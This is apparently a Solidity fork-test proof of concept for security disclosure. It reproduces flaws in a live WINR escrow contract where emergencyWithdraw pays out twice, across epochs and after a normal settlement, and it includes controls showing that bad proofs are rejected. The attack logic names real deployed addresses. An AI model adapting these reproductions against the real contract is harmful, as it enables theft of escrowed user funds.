// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function store(address target, bytes32 slot, bytes32 value) external;
    function load(address target, bytes32 slot) external view returns (bytes32);
    function deal(address who, uint256 newBalance) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWINREscrow {
    function deposit(uint256 amount) external;
    function settle(bytes32 merkleRoot, int256 toBankroll, uint256 toAdmin, address[] calldata recipients, uint256[] calldata amounts) external;
    function emergencyWithdraw(uint256 amount, uint256 epoch, bytes32[] calldata proof) external;
    function currentEpoch() external view returns (uint256);
    function settler() external view returns (address);
    function owner() external view returns (address);
    function merkleRoots(uint256) external view returns (bytes32);
    function emergencyWithdrawn(address, uint256) external view returns (bool);
    function winr() external view returns (address);
    function paused() external view returns (bool);
    function timelockDelay() external view returns (uint256);
}
contract JustBetFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant WINR = 0xD77B108d4f6cefaa0Cae9506A934e825BEccA46E;
    address constant ESCROW = 0xD75a51364440dAF83B78B9888D2b8F28eaC0D280;
    address constant BANKROLL = 0x5eD22F7693fea5A0B45dB31771aa94E941b6df8a;
    address constant ATTACKER = address(0xA11CE);
    uint256 constant WINR_BAL_SLOT = 0;
    uint256 constant WINR_SUPPLY_SLOT = 2;
    uint256 constant EXPECTED_ESCROW = 33212456016377967898021884; // 33,212,456.016377967898021884e18 at block 537910031
    function _leaf(address user, uint256 amount, uint256 epoch) internal pure returns (bytes32) {
        return keccak256(bytes.concat(keccak256(abi.encode(user, amount, epoch))));
    }
    function _fundAttacker(uint256 amount) internal {
        uint256 bankrollBal = IERC20(WINR).balanceOf(BANKROLL);
        require(uint256(vm.load(WINR, keccak256(abi.encode(BANKROLL, WINR_BAL_SLOT)))) == bankrollBal, "WINR balance slot mismatch");
        uint256 cur = uint256(vm.load(WINR, keccak256(abi.encode(ATTACKER, WINR_BAL_SLOT))));
        vm.store(WINR, keccak256(abi.encode(ATTACKER, WINR_BAL_SLOT)), bytes32(cur + amount));
        uint256 supply = IERC20(WINR).totalSupply();
        vm.store(WINR, bytes32(WINR_SUPPLY_SLOT), bytes32(supply + amount));
        vm.deal(ATTACKER, 1 ether);
    }
    function _deposit(uint256 amount) internal {
        _fundAttacker(amount);
        uint256 beforeBal = IERC20(WINR).balanceOf(ESCROW);
        vm.startPrank(ATTACKER);
        IERC20(WINR).approve(ESCROW, amount);
        IWINREscrow(ESCROW).deposit(amount);
        vm.stopPrank();
        require(IERC20(WINR).balanceOf(ESCROW) == beforeBal + amount, "escrow not credited");
    }
    function _postRoot(uint256 epoch, bytes32 root) internal {
        address settler = IWINREscrow(ESCROW).settler();
        address[] memory recipients = new address[](0);
        uint256[] memory amounts = new uint256[](0);
        vm.prank(settler);
        IWINREscrow(ESCROW).settle(root, 0, 0, recipients, amounts);
        require(IWINREscrow(ESCROW).merkleRoots(epoch) == root, "root not stored");
    }
    function test_fresh_state_at_pin_537910031() public {
        require(IWINREscrow(ESCROW).currentEpoch() == 63136, "epoch");
        require(!IWINREscrow(ESCROW).paused(), "paused");
        require(IWINREscrow(ESCROW).timelockDelay() == 86400, "timelock");
        require(IERC20(WINR).balanceOf(ESCROW) == EXPECTED_ESCROW, "escrow balance");
        require(IWINREscrow(ESCROW).owner() == 0xD4b702B51F531B50db1cDDfe85270619FE46a571, "owner");
        require(IWINREscrow(ESCROW).settler() == 0x308a0f4Fd17a4c4d4c0f57796F5eD73F1Ce50bFA, "settler");
        uint256 nz;
        for (uint256 e = 63112; e <= 63136; e++) {
            if (IWINREscrow(ESCROW).merkleRoots(e) != bytes32(0)) nz++;
        }
        require(nz >= 20, "roots inactive");
        require(IWINREscrow(ESCROW).merkleRoots(63136) != bytes32(0), "latest root zero");
    }
    function test_doubleClaimAcrossEpochs_reproduction() public {
        uint256 amount = 640_947_689316435835440718; // 640,947.6893 WINR (approx $500 live buy)
        _deposit(amount);
        uint256 e1 = IWINREscrow(ESCROW).currentEpoch() + 1;
        uint256 e2 = e1 + 1;
        _postRoot(e1, _leaf(ATTACKER, amount, e1));
        _postRoot(e2, _leaf(ATTACKER, amount, e2));
        uint256 escrowBefore = IERC20(WINR).balanceOf(ESCROW);
        bytes32[] memory emptyProof = new bytes32[](0);
        vm.startPrank(ATTACKER);
        IWINREscrow(ESCROW).emergencyWithdraw(amount, e1, emptyProof);
        IWINREscrow(ESCROW).emergencyWithdraw(amount, e2, emptyProof);
        vm.stopPrank();
        require(IERC20(WINR).balanceOf(ATTACKER) == 2 * amount, "not 2x");
        require(escrowBefore - IERC20(WINR).balanceOf(ESCROW) == 2 * amount, "transfer mismatch");
        require(IERC20(WINR).balanceOf(ESCROW) == EXPECTED_ESCROW - amount, "net drain mismatch");
    }
    function test_staleRootAfterNormalWithdrawal_reproduction() public {
        uint256 amount = 500_000e18;
        _deposit(amount);
        uint256 e1 = IWINREscrow(ESCROW).currentEpoch() + 1;
        _postRoot(e1, _leaf(ATTACKER, amount, e1));
        address[] memory recips = new address[](1); recips[0] = ATTACKER;
        uint256[] memory amts = new uint256[](1); amts[0] = amount;
        vm.prank(IWINREscrow(ESCROW).settler());
        IWINREscrow(ESCROW).settle(bytes32(0), 0, 0, recips, amts);
        require(IERC20(WINR).balanceOf(ATTACKER) == amount, "normal not paid");
        bytes32[] memory emptyProof = new bytes32[](0);
        vm.prank(ATTACKER);
        IWINREscrow(ESCROW).emergencyWithdraw(amount, e1, emptyProof);
        require(IERC20(WINR).balanceOf(ATTACKER) == 2 * amount, "stale not paid");
    }
    function test_sameEpochReplayBlocked() public {
        uint256 amount = 100_000e18;
        _deposit(amount);
        uint256 e1 = IWINREscrow(ESCROW).currentEpoch() + 1;
        _postRoot(e1, _leaf(ATTACKER, amount, e1));
        bytes32[] memory emptyProof = new bytes32[](0);
        vm.prank(ATTACKER);
        IWINREscrow(ESCROW).emergencyWithdraw(amount, e1, emptyProof);
        vm.prank(ATTACKER);
        (bool ok,) = ESCROW.call(abi.encodeWithSignature("emergencyWithdraw(uint256,uint256,bytes32[])", amount, e1, emptyProof));
        require(!ok, "same epoch replay unexpectedly passed");
    }
    function test_negativeControl_liveRootEmptyProofRejected() public {
        // A bare empty-proof call against the real live root (epoch 63136) fails; no leaf/proof is public.
        bytes32[] memory emptyProof = new bytes32[](0);
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = ESCROW.call(
            abi.encodeWithSignature("emergencyWithdraw(uint256,uint256,bytes32[])", uint256(1e18), uint256(63136), emptyProof)
        );
        require(!ok, "empty proof unexpectedly accepted");
        require(ret.length >= 4, "no revert data");
    }
    function test_negativeControl_badProofRejected() public {
        uint256 amount = 10_000e18;
        _deposit(amount);
        uint256 e1 = IWINREscrow(ESCROW).currentEpoch() + 1;
        _postRoot(e1, _leaf(ATTACKER, amount, e1));
        bytes32[] memory badProof = new bytes32[](1);
        badProof[0] = keccak256("wrong sibling");
        vm.prank(ATTACKER);
        (bool ok,) = ESCROW.call(abi.encodeWithSignature("emergencyWithdraw(uint256,uint256,bytes32[])", amount, e1, badProof));
        require(!ok, "bad proof accepted");
    }
}
